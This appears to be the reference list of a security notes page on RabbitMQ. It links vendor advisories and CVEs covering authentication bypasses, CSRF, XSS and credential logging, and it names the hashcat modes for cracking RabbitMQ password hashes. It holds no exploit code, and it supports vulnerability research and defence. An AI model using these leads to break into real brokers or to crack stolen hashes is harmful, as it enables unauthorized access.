- RabbitMQ docs: clustering (Erlang cookie as inter-node shared secret) — https://www.rabbitmq.com/docs/clustering
- GHSA-cfvg-5q96-8mhm — unauthenticated OAuth2 token-endpoint proxy admin-token mint (CVSS 9.1, CWE-306) — https://github.com/rabbitmq/rabbitmq-server/security/advisories/GHSA-cfvg-5q96-8mhm
- GHSA-c22p-g5xq-x5jm — management-API `text/plain` CSRF — https://github.com/rabbitmq/rabbitmq-server/security/advisories/GHSA-c22p-g5xq-x5jm
- GHSA-hqjp-fc45-wj4f — LDAP backend unescaped identity-variable regex ACL widening — https://github.com/rabbitmq/rabbitmq-server/security/advisories/GHSA-hqjp-fc45-wj4f
- GHSA-6q46-pxw7-rfv2 — 4.4.0 auth-cache accepts expired OAuth JWTs — https://github.com/rabbitmq/rabbitmq-server/security/advisories/GHSA-6q46-pxw7-rfv2
- GHSA-8c56-38wg-g99q — dead-letter exchange bypasses topic-level authorization — https://github.com/rabbitmq/rabbitmq-server/security/advisories/GHSA-8c56-38wg-g99q
- CVE-2026-57217 / GHSA-gpvw-75h5-3wvx — topic-authorization cross-tenant routing-key bypass (Khepri error→allow) — https://github.com/rabbitmq/rabbitmq-server/security/advisories/GHSA-gpvw-75h5-3wvx
- CVE-2025-30219 / GHSA-g58g-82mw-9m3p — management-UI stored XSS via unescaped vhost name — https://github.com/rabbitmq/rabbitmq-server/security/advisories/GHSA-g58g-82mw-9m3p
- CVE-2024-51988 / GHSA-pj33-75x5-32j4 — HTTP-API queue deletion skips `configure` check — https://github.com/rabbitmq/rabbitmq-server/security/advisories/GHSA-pj33-75x5-32j4
- CVE-2025-50200 / GHSA-gh3x-4x42-fvq8 — Basic `Authorization` header logged on error — https://github.com/rabbitmq/rabbitmq-server/security/advisories/GHSA-gh3x-4x42-fvq8
- hashcat hash modes (1420 `sha256($salt.$pass)`, 1710 `sha512($salt.$pass)` for RabbitMQ internal hashes) — https://hashcat.net/wiki/doku.php?id=example_hashes

Companion overview: [[rabbitmq|RabbitMQ / AMQP overview]].
